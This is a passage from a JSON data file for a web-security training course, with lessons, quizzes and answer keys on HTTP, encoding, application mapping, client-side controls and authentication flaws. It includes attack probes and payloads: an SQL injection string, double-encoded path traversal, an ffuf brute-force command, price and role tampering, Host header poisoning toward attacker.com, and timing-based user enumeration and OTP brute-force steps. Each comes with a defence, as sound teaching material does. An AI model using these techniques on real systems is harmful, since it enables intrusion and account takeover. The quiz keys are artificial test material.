          "Whitelisting is forbidden by modern web browser standards.",
          "Blacklisting only works on GET requests, not POST requests."
        ],
        "correctIndex": 1,
        "explanation": "It is nearly impossible to enumerate all malicious input permutations across diverse backend interpreters. Whitelisting specifies an exact strict format, rejecting everything else.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch2-3",
        "question": "An application checks if a filename contains '../' and strips it, then decodes URL entities. How can an attacker bypass this?",
        "options": [
          "By using double URL encoding such as '%252e%252e%252f'.",
          "By submitting a file larger than 10MB.",
          "By adding an authorization bearer token to the header.",
          "By using an HTTPS connection instead of HTTP."
        ],
        "correctIndex": 0,
        "explanation": "If stripping occurs before decoding, '%252e%252e%252f' passes because it does not match '../'. When the decoder later parses '%25' to '%', it yields '%2e%2e%2f', which decodes to '../', successfully navigating directories.",
        "difficulty": "Hard"
      }
    ],
    "level": "Basic",
    "topics": [
      {
        "title": "Handling User Access",
        "subtopics": [
          "Authentication",
          "Session Management",
          "Access Control"
        ]
      },
      {
        "title": "Handling User Input",
        "subtopics": [
          "Varieties of Input",
          "Approaches to Input Handling",
          "Boundary Validation",
          "Multistep Validation and Canonicalization"
        ]
      },
      {
        "title": "Handling Attackers",
        "subtopics": [
          "Handling Errors",
          "Maintaining Audit Logs",
          "Alerting Administrators",
          "Reacting to Attacks"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Managing the Application",
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "decoder",
      "label": "Try Double-URL Decoder"
    }
  },
  {
    "id": "ch3",
    "number": 3,
    "title": "Chapter 3: Web Application Technologies",
    "subtitle": "HTTP Protocol, Encoding Schemes & Server Runtimes",
    "icon": "network",
    "category": "Fundamentals",
    "readingTime": "30 min",
    "overview": "Deep dive into HTTP/1.1 and HTTP/2 mechanics, request/response headers, status codes, cookies, proxy architectures, and data encodings (URL, Base64, Hex, HTML, Unicode).",
    "sections": [
      {
        "id": "ch3-http",
        "title": "The HTTP Protocol: Requests, Responses & Headers",
        "content": "\n### Anatomy of an HTTP Transaction\n\nHTTP is a plaintext, stateless, client-server protocol. Understanding raw HTTP byte streams is the foundation of penetration testing.\n\n#### Anatomy of an HTTP Request\n```http\nPOST /api/v1/transfer HTTP/1.1\nHost: bank.example.com\nUser-Agent: Mozilla/5.0 (X11; Linux x86_64)\nAuthorization: Bearer eyJhbGciOi...\nContent-Type: application/json\nContent-Length: 48\nCookie: session_id=s8df01n4kl9a023k; secure_flag=true\n\n{\"recipient\": \"attacker\", \"amount\": 1000.00}\n```\n\n* **Request Line**: Verb (`POST`), Path (`/api/v1/transfer`), Protocol Version (`HTTP/1.1`).\n* **Headers**: Key-value pairs providing metadata (`Host`, `User-Agent`, `Cookie`).\n* **Empty Line (`\\r\\n`)**: Crucial delimiter marking the end of headers.\n* **Message Body**: Arbitrary payload (JSON, form-urlencoded, XML, binary).\n\n#### Critical HTTP Headers for Security\n* `Host`: Specifies target domain; vulnerable to Host Header Injection and SSRF if used to build absolute URLs or cache keys.\n* `Cookie` / `Set-Cookie`: Transmits session identifiers; flags include `HttpOnly` (blocks JS access), `Secure` (HTTPS only), and `SameSite` (`Strict`, `Lax`, `None`).\n* `Content-Security-Policy (CSP)`: Restricts origins from which scripts, styles, and frames can load.\n* `X-Frame-Options`: Prevents UI redressing / Clickjacking (`DENY` or `SAMEORIGIN`).\n",
        "keyTakeaways": [
          "The Host header is attacker-controlled and cannot be trusted blindly for redirects or password reset links.",
          "Cookies require HttpOnly, Secure, and SameSite attributes for basic protection."
        ]
      },
      {
        "id": "ch3-encoding",
        "title": "Encoding Schemes: URL, Unicode, HTML, Base64 & Hex",
        "content": "\n### Navigating Multi-Layered Encodings\n\nWeb architectures use diverse encodings. Attackers exploit differences in how proxies, firewalls, and backend parsers decode these formats:\n\n#### 1. URL Encoding (Percent-Encoding)\n* Replaces non-alphanumeric bytes with `%HH` where `HH` is hexadecimal ASCII.\n* Example: Space = `%20`, `'` = `%27`, `<` = `%3C`, `&` = `%26`.\n\n#### 2. HTML Entity Encoding\n* Used inside HTML documents: Named entities (`&lt;`, `&quot;`) or Decimal/Hex (`&#60;`, `&#x3C;`).\n* Browsers decode HTML entities inside HTML attributes and tags, but NOT inside `<script>` blocks!\n\n#### 3. Base64 Encoding\n* Represents binary data using 64 ASCII characters (`A-Z`, `a-z`, `0-9`, `+`, `/`) with `=` padding.\n* Frequently mistaken by junior developers for encryption\u2014Base64 is strictly an encoding and provides zero confidentiality!\n\n#### 4. Unicode & Normalization (UTF-8, UTF-16, Overlong UTF-8)\n* Unicode characters with visual equivalence (e.g., `\uff1c` U+FF1C vs `<` U+003C) can cause filter bypasses when normalized downstream.\n",
        "keyTakeaways": [
          "Encoding is NOT encryption. Base64 can be decoded instantly without a key.",
          "Always determine which layer of the application decodes which encoding and in what order."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch3-1",
        "question": "What cookie attribute prevents client-side JavaScript (e.g. from an XSS vulnerability) from reading document.cookie?",
        "options": [
          "SameSite=Strict",
          "Secure",
          "HttpOnly",
          "Domain=.example.com"
        ],
        "correctIndex": 2,
        "explanation": "The HttpOnly flag directs the browser that the cookie should not be accessible via client-side scripts such as document.cookie, mitigating session hijacking via XSS.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch3-2",
        "question": "What is the URL-encoded equivalent of the single quote character (') and double quote (\") respectively?",
        "options": [
          "%20 and %25",
          "%27 and %22",
          "%3C and %3E",
          "%0A and %0D"
        ],
        "correctIndex": 1,
        "explanation": "In ASCII hexadecimal representation, the single quote (') has hex value 0x27 (%27) and the double quote (\") has hex value 0x22 (%22).",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch3-3",
        "question": "Why is Base64 representation of a sensitive token NOT considered secure storage or transmission?",
        "options": [
          "Base64 characters cannot be sent over HTTPS.",
          "Base64 is a reversible encoding scheme with no secret key, meaning anyone can instantly decode the original plaintext.",
          "Base64 alters the hash checksum of the original data.",
          "Base64 only works on Windows operating systems."
        ],
        "correctIndex": 1,
        "explanation": "Base64 is simply a public encoding algorithm designed for data transport across binary-safe mediums. It offers zero cryptographic protection or confidentiality.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch3-code-1",
        "question": "A cookie is set with `Set-Cookie: session=xyz987; Path=/; Secure`. Which TWO critical protections are missing?",
        "options": [
          "Max-Age and Domain attributes",
          "HttpOnly (blocks JS document.cookie access) and SameSite (mitigates CSRF)",
          "Base64 encoding and SHA-256 signature",
          "CORS and X-Powered-By attributes"
        ],
        "correctIndex": 1,
        "explanation": "Without HttpOnly, an XSS payload can steal the session via document.cookie. Without SameSite=Lax/Strict, browsers attach the cookie on cross-site requests, enabling CSRF.",
        "difficulty": "Medium"
      }
    ],
    "level": "Basic",
    "topics": [
      {
        "title": "The HTTP Protocol",
        "subtopics": [
          "HTTP Requests",
          "HTTP Responses",
          "HTTP Methods",
          "URLs",
          "REST",
          "HTTP Headers",
          "Cookies",
          "Status Codes",
          "HTTPS",
          "HTTP Proxies",
          "HTTP Authentication"
        ]
      },
      {
        "title": "Web Functionality",
        "subtopics": [
          "Server-Side Functionality",
          "Client-Side Functionality",
          "State and Sessions"
        ]
      },
      {
        "title": "Encoding Schemes",
        "subtopics": [
          "URL Encoding",
          "Unicode Encoding",
          "HTML Encoding",
          "Base64 Encoding",
          "Hex Encoding",
          "Remoting and Serialization Frameworks"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Next Steps",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "decoder",
      "label": "Open HTTP Encoder/Decoder"
    },
    "cheatSheet": [
      {
        "title": "URL Encode Quote",
        "probe": "' OR 1=1--",
        "payload": "%27%20OR%201%3D1--",
        "defense": "Decode once at boundary, then parameterize."
      },
      {
        "title": "Double URL Encode",
        "probe": "../",
        "payload": "%252e%252e%252f",
        "defense": "Canonicalize fully before security validation."
      },
      {
        "title": "Cookie Flags",
        "probe": "document.cookie",
        "payload": "Set-Cookie: sid=abc; Secure; HttpOnly; SameSite=Lax",
        "defense": "Set HttpOnly + Secure + SameSite on every auth cookie."
      }
    ]
  },
  {
    "id": "ch4",
    "number": 4,
    "title": "Chapter 4: Mapping the Application",
    "subtitle": "Enumerating Content, Spidering & Attack Surface Discovery",
    "icon": "map",
    "category": "Reconnaissance",
    "readingTime": "25 min",
    "overview": "Master the art of mapping a web application's visible and hidden attack surface. Learn automated spidering, user-directed spidering, directory brute-forcing, parameter discovery, and server-side technology profiling.",
    "sections": [
      {
        "id": "ch4-spidering",
        "title": "Enumerating Content: Spidering & Hidden Discovery",
        "content": "\n### Mapping Visible vs. Hidden Functionality\n\nMapping forms the foundation of all subsequent testing. Missing a single administrative endpoint or forgotten backup file can mean missing a critical vulnerability.\n\n#### Automated Spidering vs. User-Directed Spidering\n* **Automated Spidering**: Crawlers parse HTML tags (`<a href>`, `<form action>`, `<img src>`) and follow links recursively.\n  * *Limitation*: Fails against complex JavaScript SPAs, multi-step wizards, authentication logouts, and destructive actions (e.g., automated crawlers clicking 'Delete Account').\n* **User-Directed Spidering (Golden Standard)**: The penetration tester browses the entire application manually with an intercepting proxy logging all requests, ensuring all dynamic user paths and authenticated flows are captured.\n\n#### Discovering Hidden Content & Dark Paths\n1. **Directory & File Brute Forcing**: Using wordlists (`SecLists`, `dirsearch`, `gobuster`, `ffuf`) to uncover unlinked files:\n   * Backup files: `config.php.bak`, `index.php~`, `database.sql`, `.env`, `.git/`\n   * Admin panels: `/admin`, `/manage`, `/console`, `/actuator/health`\n2. **Robots.txt & Sitemap.xml**: Frequently list sensitive directories explicitly intended to be hidden from search engines!\n3. **Client-Side Source Code Inspection**: Scanning JavaScript bundles (Webpack chunks, sourcemaps) for API endpoints, internal staging URLs, and hardcoded secrets.\n",
        "keyTakeaways": [
          "Automated spiders alone are insufficient for modern interactive applications.",
          "Always check robots.txt, sitemap.xml, and client-side JavaScript source maps for hidden routes."
        ]
      },
      {
        "id": "ch4-surface",
        "title": "Analyzing Application & Mapping Attack Surface",
        "content": "\n### Profiling Technologies & Entry Points\n\nOnce content is discovered, the penetration tester analyzes the target to construct a precise mental model:\n\n#### 1. Identifying Server-Side Technologies\n* **HTTP Response Headers**: `Server`, `X-Powered-By`, `X-AspNet-Version`.\n* **Cookie Formats**: `PHPSESSID` (PHP), `JSESSIONID` (Java/Tomcat), `ASP.NET_SessionId` (Microsoft), `connect.sid` (Node/Express).\n* **URL Structures & Extensions**: RESTful paths, `.jsp`, `.do` (Struts), `.aspx` (ASP.NET), `.action`.\n* **Error Signatures**: Custom 404 pages or unhandled exception traces revealing underlying framework versions.\n\n#### 2. Documenting Entry Points for Input\nEvery parameter that accepts user data is an entry point:\n* URL parameters (Query string: `?id=10&page=2`)\n* POST body parameters (Form, JSON, XML)\n* HTTP request headers (`User-Agent`, `Referer`, `Origin`, `Host`, custom headers)\n* REST path parameters (`/api/users/{id}/orders`)\n* Cookie values\n",
        "keyTakeaways": [
          "Map out every single parameter across all requests before testing attacks.",
          "Fingerprint server technologies to select relevant exploit payloads."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch4-1",
        "question": "Why is 'user-directed spidering' typically superior to purely automated crawling when mapping a modern web application?",
        "options": [
          "Automated crawlers cannot handle HTTPS encryption.",
          "Automated crawlers may trigger destructive operations (like deleting accounts), get trapped in recursive loops, or miss JavaScript-driven workflows that require human interaction.",
          "User-directed spidering does not require a web proxy.",
          "Automated crawlers are illegal in all jurisdictions."
        ],
        "correctIndex": 1,
        "explanation": "Automated crawlers lack context: they might submit forms that delete data, log the session out prematurely, or fail to render client-side JavaScript Single Page Applications (SPAs).",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch4-2",
        "question": "A web application sets the cookie `JSESSIONID=A1B2C3D4...`. What backend application technology is most likely running?",
        "options": [
          "PHP",
          "Java (e.g., Apache Tomcat, WildFly, Spring)",
          "Ruby on Rails",
          "Node.js Express"
        ],
        "correctIndex": 1,
        "explanation": "JSESSIONID is the standard default session cookie name generated by Java Servlet containers such as Apache Tomcat, Jetty, and JBoss/WildFly.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch4-3",
        "question": "During directory brute-forcing, an endpoint returns HTTP 403 Forbidden. What should a penetration tester conclude?",
        "options": [
          "The resource does not exist on the server.",
          "The resource exists, but access is restricted; this endpoint should be cataloged and probed for authorization bypasses.",
          "The web server has crashed.",
          "The penetration test is over."
        ],
        "correctIndex": 1,
        "explanation": "HTTP 403 confirms the resource exists on the server. Attackers target 403 endpoints with path manipulation, header tampering (X-Forwarded-For, X-Original-URL), or alternate HTTP verbs.",
        "difficulty": "Medium"
      }
    ],
    "level": "Basic",
    "topics": [
      {
        "title": "Enumerating Content and Functionality",
        "subtopics": [
          "Web Spidering",
          "User-Directed Spidering",
          "Discovering Hidden Content",
          "Application Pages Versus Functional Paths",
          "Discovering Hidden Parameters"
        ]
      },
      {
        "title": "Analyzing the Application",
        "subtopics": [
          "Identifying Entry Points for User Input",
          "Identifying Server-Side Technologies",
          "Identifying Server-Side Functionality",
          "Mapping the Attack Surface"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ],
    "cheatSheet": [
      {
        "title": "Hidden Files",
        "probe": "/robots.txt, /.git/HEAD",
        "payload": "ffuf -u http://target/FUZZ -w common.txt -mc 200,301,403",
        "defense": "Block dotfiles (.git, .env) at web server config."
      },
      {
        "title": "JS Route Discovery",
        "probe": "app.js, bundle.js",
        "payload": "Search for /api/, fetch(, axios., debug=",
        "defense": "Never embed secrets or admin flags in client bundles."
      }
    ]
  },
  {
    "id": "ch5",
    "number": 5,
    "title": "Chapter 5: Bypassing Client-Side Controls",
    "subtitle": "Manipulating Hidden Fields, Cookies, ViewState & Form Validation",
    "icon": "unlock",
    "category": "Client-Side Controls",
    "readingTime": "25 min",
    "overview": "Learn how developers erroneously rely on client-side controls (HTML form limits, hidden fields, disabled buttons, JavaScript validation, ASP.NET ViewState) and how intercepting proxies bypass them effortlessly.",
    "sections": [
      {
        "id": "ch5-transmission",
        "title": "Transmitting Data Via the Client: The Fatal Mistake",
        "content": "\n### Why Storing Critical State on the Client Fails\n\nMany applications transmit sensitive application data to the client, expecting the browser to send it back unmodified in subsequent requests.\n\n#### 1. Hidden Form Fields\n```html\n<!-- Vulnerable Checkout Form -->\n<form action=\"/process_order\" method=\"POST\">\n  <input type=\"hidden\" name=\"item_id\" value=\"1054\">\n  <input type=\"hidden\" name=\"price\" value=\"499.00\">\n  <input type=\"text\" name=\"quantity\" value=\"1\">\n  <button type=\"submit\">Buy Now</button>\n</form>\n```\n* **Attack**: The attacker uses Burp Suite or browser DevTools to change `price=499.00` to `price=0.01` before submission. If the server trusts this parameter without re-querying the database price, fraud succeeds!\n\n#### 2. Tampering with Cookies & URL Parameters\n* Storing user roles in cookies (`role=user; is_admin=false`) or query strings (`?discount=0`).\n* If not cryptographically signed (HMAC) or stored in an encrypted server-side session, users can alter their permissions at will.\n\n#### 3. ASP.NET ViewState\n* ASP.NET serializes page state into a Base64-encoded string (`__VIEWSTATE`).\n* If `EnableViewStateMac` is disabled or ViewState encryption is omitted, attackers can decode the state, modify values, and potentially achieve Remote Code Execution (RCE) via insecure deserialization!\n",
        "keyTakeaways": [
          "Never rely on hidden fields for prices, privileges, or business logic states.",
          "Store authoritative data in server-side session stores or use cryptographically signed tamper-proof tokens."
        ]
      },
      {
        "id": "ch5-form-validation",
        "title": "Bypassing Form Controls: Length, Scripts & Extensions",
        "content": "\n### Evading Client-Side Validation\n\nWeb forms frequently enforce restrictions using browser-side mechanisms:\n\n1. **HTML Length Limits (`maxlength=\"20\"`)**:\n   * Easily removed by editing the HTML attribute in browser Inspector or submitting a 1,000-character payload via curl or Burp Repeater.\n2. **JavaScript Regex Validation**:\n   * Forms executing `onsubmit=\"return validateEmail()\"`: The client validation can be disabled entirely in browser settings or simply bypassed by sending the POST request directly from a proxy.\n3. **Disabled Form Elements (`disabled`)**:\n   * Browsers do not submit `disabled` fields. Attackers remove the `disabled` attribute or manually inject the parameter into the raw HTTP body.\n4. **Thick Clients & Browser Extensions**:\n   * Flash, Silverlight, Java Applets, or mobile applications communicating via HTTP/WebSocket.\n   * Can be decompiled (`jadx`, `ghidra`, `dnSpy`) to extract API endpoints, algorithms, and cryptographic keys.\n",
        "keyTakeaways": [
          "Client-side validation improves user experience, but provides ZERO security.",
          "Every validation rule implemented on the client MUST be duplicated on the server."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch5-1",
        "question": "An e-commerce website sends `<input type='hidden' name='price' value='199.99'>` in the checkout form. How should this application be fixed?",
        "options": [
          "Encode the price using Base64 so the user cannot read it.",
          "Set `readonly='true'` on the input element.",
          "Store product prices exclusively in the backend database and look up the authoritative price using the item ID upon checkout.",
          "Validate the price on the client side using JavaScript."
        ],
        "correctIndex": 2,
        "explanation": "Never trust financial or privilege data submitted by the client. The server must retrieve the actual product price directly from its own trusted database.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch5-2",
        "question": "What is the primary risk of an ASP.NET application having `EnableViewStateMac` set to false?",
        "options": [
          "The application will not render on mobile devices.",
          "Attackers can tamper with the ViewState content without detection, potentially enabling parameter tampering and deserialization attacks.",
          "Passwords will be saved in plaintext on the user's hard drive.",
          "The web server will reject all HTTPS connections."
        ],
        "correctIndex": 1,
        "explanation": "The Message Authentication Code (MAC) verifies that ViewState has not been tampered with. Without MAC validation, an attacker can modify state values or craft malicious serialized payloads.",
        "difficulty": "Hard"
      },
      {
        "id": "q-ch5-3",
        "question": "Why is client-side JavaScript form validation considered a usability feature rather than a security control?",
        "options": [
          "JavaScript is an outdated programming language.",
          "Users can bypass client-side JavaScript validation simply by modifying the script, disabling JS, or submitting raw HTTP requests via a proxy.",
          "Browsers refuse to execute regular expressions.",
          "JavaScript validation can only run on Windows machines."
        ],
        "correctIndex": 1,
        "explanation": "Because the browser and network requests are under complete user control, any client-side JavaScript check can be bypassed effortlessly by intercepting the HTTP request.",
        "difficulty": "Easy"
      }
    ],
    "level": "Basic",
    "topics": [
      {
        "title": "Transmitting Data Via the Client",
        "subtopics": [
          "Hidden Form Fields",
          "HTTP Cookies",
          "URL Parameters",
          "The Referer Header",
          "Opaque Data",
          "The ASP.NET ViewState"
        ]
      },
      {
        "title": "Capturing User Data: HTML Forms",
        "subtopics": [
          "Length Limits",
          "Script-Based Validation",
          "Disabled Elements"
        ]
      },
      {
        "title": "Capturing User Data: Browser Extensions",
        "subtopics": [
          "Common Browser Extension Technologies",
          "Approaches to Browser Extensions",
          "Intercepting Traffic from Browser Extensions",
          "Decompiling Browser Extensions",
          "Attaching a Debugger",
          "Native Client Components"
        ]
      },
      {
        "title": "Handling Client-Side Data Securely",
        "subtopics": [
          "Transmitting Data Via the Client",
          "Validating Client-Generated Data",
          "Logging and Alerting"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
      "lab": "idor",
      "label": "Practice Client-Side Tampering"
    },
    "cheatSheet": [
      {
        "title": "Hidden Field Tamper",
        "probe": "role=user&price=100",
        "payload": "role=admin&price=1",
        "defense": "Derive prices and roles exclusively from server-side records."
      },
      {
        "title": "Read-Only / Disabled",
        "probe": "<input disabled>",
        "payload": "Replay raw POST request via Burp Repeater",
        "defense": "Enforce field allowlists on every server endpoint."
      }
    ]
  },
  {
    "id": "ch6",
    "number": 6,
    "title": "Chapter 6: Attacking Authentication",
    "subtitle": "Brute Force, Credential Stuffing & Password Reset Vulnerabilities",
    "icon": "key",
    "category": "Authentication & Sessions",
    "readingTime": "30 min",
    "overview": "Analyze design and implementation flaws in web authentication: username enumeration, brute-force vulnerabilities, verbose failure messages, insecure password reset flows, remember-me tokens, and credential storage.",
    "sections": [
      {
        "id": "ch6-design-flaws",
        "title": "Design Flaws: Enumeration, Brute Force & Verbose Errors",
        "content": "\n### Common Authentication Design Weaknesses\n\nAuthentication is the front door of any web application. Minor logical oversights allow attackers to breach accounts wholesale.\n\n#### 1. Username Enumeration\nWhen an application behaves differently depending on whether an entered username exists:\n* **Message Differences**: 'Invalid password' vs. 'User does not exist'.\n* **HTTP Status Code Differences**: 200 OK vs. 404 Not Found.\n* **Timing Attacks**: The application spends 300ms hashing a password with bcrypt for valid users, but returns instantly (10ms) when the username is not found!\n* *Remediation*: Return uniform error messages: 'Invalid username or password' and use constant-time dummy hashing for nonexistent users.\n\n#### 2. Brute-Force & Credential Stuffing Vulnerabilities\n* Lack of rate limiting on login endpoints.\n* Failure to protect secondary login endpoints (e.g., mobile API `/api/v1/login`, SSO endpoints, SOAP services).\n* Bypassing rate limits using IP rotation, `X-Forwarded-For` spoofing, or submitting requests concurrently via race conditions.\n\n#### 3. Password Reset & Recovery Flaws\n* Predictable password reset tokens (e.g., MD5 of timestamp or user email).\n* Token leakage via `Referer` headers when the reset page links to external third-party assets (analytics, CDNs).\n* Host Header Poisoning: Modifying `Host: attacker.com` during password reset request causes the server to generate `https://attacker.com/reset?token=xyz` in the user's email!\n",
        "keyTakeaways": [
          "Always use generic authentication failure responses with constant-time execution.",
          "Protect all login entry points (including APIs) with robust rate-limiting and MFA."
        ]
      },
      {
        "id": "ch6-implementation",
        "title": "Implementation Flaws: Storage & Multi-Stage Logins",
        "content": "\n### Storage, Fail-Open Logins & Multi-Stage Flaws\n\nEven well-designed authentication workflows can fail due to coding bugs:\n\n#### 1. Insecure Credential Storage\n* Plaintext storage or outdated hashing algorithms (MD5, SHA-1, unsalted SHA-256).\n* Fast hashes are vulnerable to offline GPU cracking (billions of hashes/sec with Hashcat).\n* *Secure Standard*: Adaptive slow hashing algorithms: **Argon2id**, **bcrypt**, or **PBKDF2** with individual cryptographic salts and appropriate work factors.\n\n#### 2. Fail-Open Authentication Bugs\n```php\n// Vulnerable PHP comparison\nif ($user_input == $stored_password_hash) { ... }\n// If $stored_password_hash is null/empty due to DB error, or type juggling triggers:\n// \"0e1234...\" == \"0e9999...\" evaluates to true!\n```\n\n#### 3. Flaws in Multi-Stage Logins (2FA / MFA Bypasses)\n* Step 1: User enters username and password. Server sets session cookie `logged_in=partial`.\n* Step 2: User is redirected to `/verify_mfa`.\n* *Vulnerability*: The user navigates directly to `/dashboard` without completing Step 2, and the server fails to verify that MFA verification was completed!\n",
        "keyTakeaways": [
          "Always use constant-time string comparisons (`hash_equals`) and modern key derivation functions (Argon2id/bcrypt).",
          "Multi-stage logins must enforce state machines where access is denied until all stages are validated."
        ]
      },
      {
        "id": "ch6-interview-deep-dive",
        "title": "Interview Deep-Dives, Bypasses & Q&A",
        "content": "### Interview Deep-Dives & Real-World Bypasses\n\n\n#### Brute-Forcible Login\n\nAuthentication endpoints without rate limiting allow attackers to guess passwords or perform credential stuffing attacks. Interviewers want to hear about layered defense beyond basic IP blocking.\n\n```\n# Attack Surface: Secondary login routes often lack rate limits\nPOST /api/v1/auth/token\nPOST /mobile/login\nPOST /xmlrpc.php\nPOST /soap/auth\n\n# Mitigation Strategy: Multi-factor throttling\n- Per-account failure counter (lockout or progressive delay)\n- Per-IP rate limiting with token bucket algorithms\n- CAPTCHA step-up after 3 failed attempts\n- Anomaly scoring (impossible travel, new user-agent)\n```\n\n> **Q: Why is IP-based rate limiting alone flawed for login security? \u2014 A: Attackers distribute requests across thousands of residential proxy IPs or spoof headers (X-Forwarded-For). Defenses must throttle per-account and require proof-of-work (CAPTCHA).**\n\n#### Verbose Failure Messages\n\nDifferentiating error messages between nonexistent accounts and incorrect passwords allows attackers to compile valid corporate email lists (username enumeration).\n\n```\n# VULNERABLE RESPONSE (Leaks user existence):\nHTTP/1.1 200 OK\n{\"error\": \"Password does not match user account\"}\n\n# VULNERABLE TIMING (Side-channel leak):\nNonexistent user -> returns in 12ms\nExisting user -> bcrypt hashing runs for 280ms -> 268ms difference!\n\n# SECURE RESPONSE:\nHTTP/1.1 401 Unauthorized\n{\"error\": \"Invalid username or password\"}\n-- Ensure backend performs a dummy bcrypt hash on invalid users to maintain constant response timing!\n```\n\n> **Q: How do you fix username enumeration via timing attacks during login? \u2014 A: Always return identical error wording. If a username does not exist, compute a dummy password hash with the same work factor to ensure response time remains constant.**",
        "keyTakeaways": [
          "Enforce rate limiting on both the username/account target and the requesting IP address.",
          "Return uniform error messages and ensure constant-time server execution for all authentication paths."
        ]
      },
      {
        "id": "ch6-lab-playbook",
        "title": "Step-by-Step Auth Playbook: Timing Leaks, Reset OTP Brute Force & Dummy Hashing",
        "content": "\n### Practical Authentication Attack & Defense Guide\n\nFollow this step-by-step workflow to test both Login and Password Reset endpoints like a pentester:\n\n#### 1. Easy & Medium Login: Verbose Errors + Real Latency Enumeration\n* **Easy**: Send `nobody` vs. `admin` with a wrong password. The server leaks account existence openly (`User account does not exist` vs. `Incorrect password for valid user`).\n* **Medium Timing Side-Channel**: The error text is identical (`Invalid credentials`), so text alone hides the truth — **look at the response time (`ms`)!**\n  * Unknown user (`nobody`): skips bcrypt/slow hashing → responds in **~8–15ms**.\n  * Real user (`admin`): executes slow password hash verification → responds in **~240ms**!\n* **Hard Subtle Timing Leak**: Even when the delay difference shrinks to **~60ms** (using fewer hash rounds or a subtle early-exit path), sending multiple requests for `nobody` vs. `admin` reveals a consistent statistical latency gap.\n\n#### 2. Password Reset Flaw: Unthrottled 4-Digit OTP / PIN Brute Force\n* **Why It Fails**: If `/reset` sends a short **4-digit numeric OTP** (`0000`–`9999` = only 10,000 guesses) without per-account rate limiting or attempt lockouts, an attacker (or Burp Intruder) can try all 10,000 codes in seconds and reset any user's password — including `admin`!\n* Even a 6-digit PIN without lockout fails if common/leaked PINs are checked or high concurrency is allowed.\n\n#### 3. Patched Login: Why `nobody` and `admin` Both Take ~240ms\n* **The Fix — Constant-Time Dummy Hash**: When the entered username does not exist in the database, a hardened backend still runs a **dummy hash** (`bcrypt.checkpw(password, DUMMY_HASH)`) taking ~240ms before returning `401 Unauthorized`.\n* As a result, an attacker measuring response latency sees identical ~240ms timing for both real and nonexistent usernames!\n",
        "keyTakeaways": [
          "Measure millisecond latency (`ms`) whenever error messages look identical — a ~60ms–240ms gap proves a username exists.",
          "Short 4-digit reset OTPs are trivially brute-forced if the endpoint lacks per-account lockouts and expiration.",
          "Patched login endpoints run a dummy hash on unknown usernames so all failures return in constant time."
        ]
      }
    ],
    "quiz": [
      {
        "id": "q-ch6-1",
        "question": "Which response message from a login endpoint leaks username existence and enables account enumeration?",
        "options": [
          "'Invalid username or password'",
          "'Authentication failed. Please check your credentials.'",
          "'Incorrect password for user admin@example.com'",
          "'System temporarily unavailable'"
        ],
        "correctIndex": 2,
        "explanation": "Telling the user that the password is incorrect explicitly confirms that the username exists in the database, allowing an attacker to compile a list of valid target accounts.",
        "difficulty": "Easy"
      },
      {
        "id": "q-ch6-2",
        "question": "How does Host Header Poisoning compromise a password reset workflow?",
        "options": [
          "It causes the web server to run a buffer overflow.",
          "If the application uses the Host header to build the reset link, an attacker modifies the Host header to their own server, receiving the secret reset token when the victim clicks the link.",
          "It decrypts the user's password in transit.",
          "It disables HTTPS encryption on the reset page."
        ],
        "correctIndex": 1,
        "explanation": "If the backend constructs the reset URL like `https://` + `request.headers['Host']` + `/reset?token=...`, an attacker can trigger a reset with `Host: evil.com`, causing the victim to receive a link to the attacker's server with their token.",
        "difficulty": "Hard"
      },
      {
        "id": "q-ch6-3",
        "question": "Why is SHA-256 without a work factor considered inadequate for storing user passwords?",
        "options": [
          "SHA-256 has been mathematically broken and has collisions.",
          "SHA-256 is designed to be blazingly fast; modern GPUs can compute billions of SHA-256 hashes per second, making offline brute-force and rainbow table attacks extremely cheap.",
          "SHA-256 only runs on 32-bit CPU architectures.",
          "SHA-256 hashes cannot be stored in SQL databases."
        ],
        "correctIndex": 1,
        "explanation": "Cryptographic hash functions like SHA-256 are engineered for speed, which aids attackers cracking passwords. Password storage requires slow, memory-hard algorithms like Argon2id or bcrypt.",
        "difficulty": "Medium"
      },
      {
        "id": "q-ch6-code-1",
        "question": "Review this login API: unknown usernames return 401 in 8ms, valid usernames with wrong password return 401 in 240ms. Both return 'Invalid credentials'. What vulnerability remains?",
        "options": [
          "SQL Injection",
          "Cross-Site Scripting",
          "Username enumeration via response timing side-channel",
          "Path Traversal"
        ],
        "correctIndex": 2,
        "explanation": "Password hashing (bcrypt/Argon2) only runs when the user exists, creating a ~232ms timing difference. Fix it by computing a dummy hash when the username is not found.",
        "difficulty": "Hard"
      }
    ],
    "level": "Intermediate",
    "topics": [
      {
        "title": "Authentication Technologies & Protocols",
        "subtopics": [
          "Authentication Technologies"
        ]
      },
      {
        "title": "Design Flaws in Authentication Mechanisms",
        "subtopics": [
          "Bad Passwords",
          "Brute-Forcible Login",
          "Verbose Failure Messages",
          "Vulnerable Transmission of Credentials",
          "Password Change Functionality",
          "Forgotten Password Functionality",
          "\"Remember Me\" Functionality",
          "User Impersonation Functionality",
          "Incomplete Validation of Credentials",
          "Nonunique Usernames",
          "Predictable Usernames",
          "Predictable Initial Passwords",
          "Insecure Distribution of Credentials"
        ]
      },
      {
        "title": "Implementation Flaws in Authentication",
        "subtopics": [
          "Fail-Open Login Mechanisms",
          "Defects in Multistage Login Mechanisms",
          "Insecure Storage of Credentials"
        ]
      },
      {
        "title": "Securing Authentication",
        "subtopics": [
          "Use Strong Credentials",
          "Handle Credentials Secretively",
          "Validate Credentials Properly",
          "Prevent Information Leakage",
          "Prevent Brute-Force Attacks",
          "Prevent Misuse of the Password Change Function",
          "Prevent Misuse of the Account Recovery Function",
          "Log, Monitor, and Notify"
        ]
      },
      {
        "title": "Summary & Review",
        "subtopics": [
          "Summary",
          "Questions"
        ]
      }
    ],
    "labLink": {
